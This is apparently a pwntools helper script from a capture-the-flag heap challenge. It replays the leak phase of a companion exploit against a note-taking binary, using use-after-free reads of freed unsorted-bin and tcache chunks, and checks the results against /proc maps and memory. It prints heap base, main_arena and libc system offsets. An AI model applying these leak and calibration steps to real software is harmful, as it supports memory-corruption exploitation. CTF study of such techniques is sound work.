#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Offset calibration helper (NOT part of the exploit).

Replays the leak phase of exp.py against the challenge binary and reads
/proc/<pid>/maps + /proc/<pid>/mem to print the ground-truth addresses.
Use this to re-derive the three constants in exp.py when the target libc
version changes:

    C_DATA_OFF / D_DATA_OFF  -- offsets of the tcache chunks from heap base
    UNSORTED_FD_OFF          -- main_arena + 0x60 minus libc base
"""
import os

from pwn import *

context.update(arch="amd64", os="linux", log_level="error")

HERE = os.path.dirname(os.path.abspath(__file__))
CHAL_DIR = os.path.abspath(os.path.join(HERE, "..", "challenge"))
BIN = os.path.join(CHAL_DIR, "cloudnote")
LIBC = os.environ.get("LIBC", "/lib/x86_64-linux-gnu/libc.so.6")

elf = ELF(BIN, checksec=False)
libc = ELF(LIBC, checksec=False)


def start():
    return process(BIN, cwd=CHAL_DIR)


def create(io, idx, size, data):
    io.recvuntil(b"> ")
    io.sendline(b"1")
    io.recvuntil(b"slot> ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"size> ")
    io.sendline(str(size).encode())
    io.recvuntil(b"data> ")
    io.send(data)


def show(io, idx, size):
    io.recvuntil(b"> ")
    io.sendline(b"3")
    io.recvuntil(b"slot> ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"content: ")
    return io.recvn(size)


def delete(io, idx):
    io.recvuntil(b"> ")
    io.sendline(b"4")
    io.recvuntil(b"slot> ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"note removed")


def maps(pid):
    out = {}
    with open("/proc/%d/maps" % pid) as f:
        for line in f:
            parts = line.split()
            if len(parts) < 6:
                continue
            lo = int(parts[0].split("-")[0], 16)
            name = parts[5]
            if name == "[heap]":
                out.setdefault("heap", lo)
            if name.endswith("libc.so.6"):
                out.setdefault("libc", lo)
    return out


def read_mem(pid, addr, n):
    with open("/proc/%d/mem" % pid, "rb") as f:
        f.seek(addr)
        return f.read(n)


def probe():
    io = start()
    pid = io.pid
    print("pid = %d" % pid)

    create(io, 0, 0x4F0, b"A" * 0x4F0)
    create(io, 1, 0x18, b"B" * 0x18)
    create(io, 2, 0x18, b"C" * 0x18)
    create(io, 3, 0x18, b"D" * 0x18)

    notes = elf.sym["notes"]
    raw = read_mem(pid, notes, 16 * 16)
    ptr = {}
    for i in range(16):
        size, data = u64(raw[i * 16:i * 16 + 8]), u64(raw[i * 16 + 8:i * 16 + 16])
        if data:
            ptr[i] = data
            print("notes[%d] size=0x%x data=%#x" % (i, size, data))

    delete(io, 0)
    leak = show(io, 0, 0x4F0)
    fd, bk = u64(leak[0:8]), u64(leak[8:16])
    print("unsorted bin fd=%#x bk=%#x" % (fd, bk))

    delete(io, 2)
    delete(io, 3)
    leak = show(io, 2, 0x18)
    tc_fd, tc_key = u64(leak[0:8]), u64(leak[8:16])
    print("tcache tail C: fd=%#x key=%#x" % (tc_fd, tc_key))

    m = maps(pid)
    heap, libc_base = m["heap"], m["libc"]
    print("maps: heap_base=%#x libc_base=%#x" % (heap, libc_base))
    print("A data - heap = %#x" % (ptr[0] - heap))
    print("B data - heap = %#x" % (ptr[1] - heap))
    print("C data - heap = %#x" % (ptr[2] - heap))
    print("D data - heap = %#x" % (ptr[3] - heap))
    print("heap_base from leak (fd<<12) = %#x (match=%s)"
          % (tc_fd << 12, (tc_fd << 12) == heap))
    print("tcache key - heap = %#x (random tcache_key, not a pointer)" % (tc_key - heap))
    print("unsorted fd - libc_base = %#x" % (fd - libc_base))
    print("main_arena offset = %#x" % (fd - 0x60 - libc_base))
    print("libc system   off = %#x" % libc.sym["system"])
    print("libc free     off = %#x" % libc.sym["free"])
    print("libc putchar  off = %#x" % libc.sym["putchar"])
    io.close()


if __name__ == "__main__":
    print("===== run 1 =====")
    probe()
    print("===== run 2 (ASLR: different heap/libc base, different tcache key) =====")
    probe()
